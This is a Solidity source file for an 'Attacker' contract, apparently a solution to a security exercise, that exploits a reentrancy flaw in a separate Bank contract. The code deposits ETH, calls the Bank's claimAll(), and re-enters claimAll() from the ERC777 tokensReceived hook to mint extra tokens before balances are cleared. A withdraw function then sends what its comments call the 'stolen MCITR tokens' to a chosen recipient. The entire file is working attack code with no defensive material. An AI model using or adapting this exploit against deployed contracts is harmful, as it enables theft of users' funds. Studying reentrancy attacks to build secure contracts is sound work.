pragma solidity ^0.8.17;

import "@openzeppelin/contracts/access/AccessControl.sol";
import "@openzeppelin/contracts/token/ERC777/ERC777.sol";
import "@openzeppelin/contracts/token/ERC777/IERC777Recipient.sol";
import "@openzeppelin/contracts/interfaces/IERC1820Registry.sol";
import "./Bank.sol";

contract Attacker is AccessControl, IERC777Recipient {
    bytes32 public constant ATTACKER_ROLE = keccak256("ATTACKER_ROLE");

    IERC1820Registry private _erc1820 =
        IERC1820Registry(
            0x1820a4B7618BdE71Dce8cdc73aAB6C95905faD24
        );

    bytes32 private constant TOKENS_RECIPIENT_INTERFACE_HASH =
        keccak256("ERC777TokensRecipient");

    uint8 depth = 0;
    uint8 max_depth = 2;

    Bank public bank;

    event Deposit(uint256 amount);
    event Recurse(uint8 depth);

    constructor(address admin) {
        _grantRole(DEFAULT_ADMIN_ROLE, admin);
        _grantRole(ATTACKER_ROLE, admin);

        _erc1820.setInterfaceImplementer(
            address(this),
            TOKENS_RECIPIENT_INTERFACE_HASH,
            address(this)
        );
    }

    function setTarget(
        address bank_address
    ) external onlyRole(ATTACKER_ROLE) {
        require(
            bank_address != address(0),
            "Invalid bank address"
        );

        bank = Bank(bank_address);

        _grantRole(ATTACKER_ROLE, address(this));

        // bank.token() returns the MCITR token contract.
        _grantRole(
            ATTACKER_ROLE,
            address(bank.token())
        );
    }

    /*
       Deposit ETH into the Bank and then call the vulnerable
       claimAll() function to begin the attack.
    */
    function attack(uint256 amt) public payable {
        require(
            address(bank) != address(0),
            "Target bank not set"
        );

        require(
            amt > 0,
            "Attack amount must be positive"
        );

        require(
            msg.value == amt,
            "Incorrect ETH amount"
        );

        depth = 0;

        bank.deposit{value: amt}();

        emit Deposit(amt);

        bank.claimAll();
    }

    /*
       Send the stolen MCITR tokens to the recipient.
    */
    function withdraw(
        address recipient
    ) public onlyRole(ATTACKER_ROLE) {
        require(
            recipient != address(0),
            "Invalid recipient"
        );

        ERC777 token = bank.token();

        token.send(
            recipient,
            token.balanceOf(address(this)),
            ""
        );
    }

    /*
       This hook is called while Bank.claimAll() is still executing.

       Because the Bank does not set balances[msg.sender] to zero
       until after minting, this contract can call claimAll() again.
    */
    function tokensReceived(
        address,
        address from,
        address,
        uint256,
        bytes calldata,
        bytes calldata
    ) external {
        require(
            address(bank) != address(0),
            "Target bank not set"
        );

        require(
            msg.sender == address(bank.token()),
            "Invalid token"
        );

        if (
            from == address(0) &&
            depth < max_depth
        ) {
            depth += 1;

            emit Recurse(depth);

            bank.claimAll();
        }
    }
}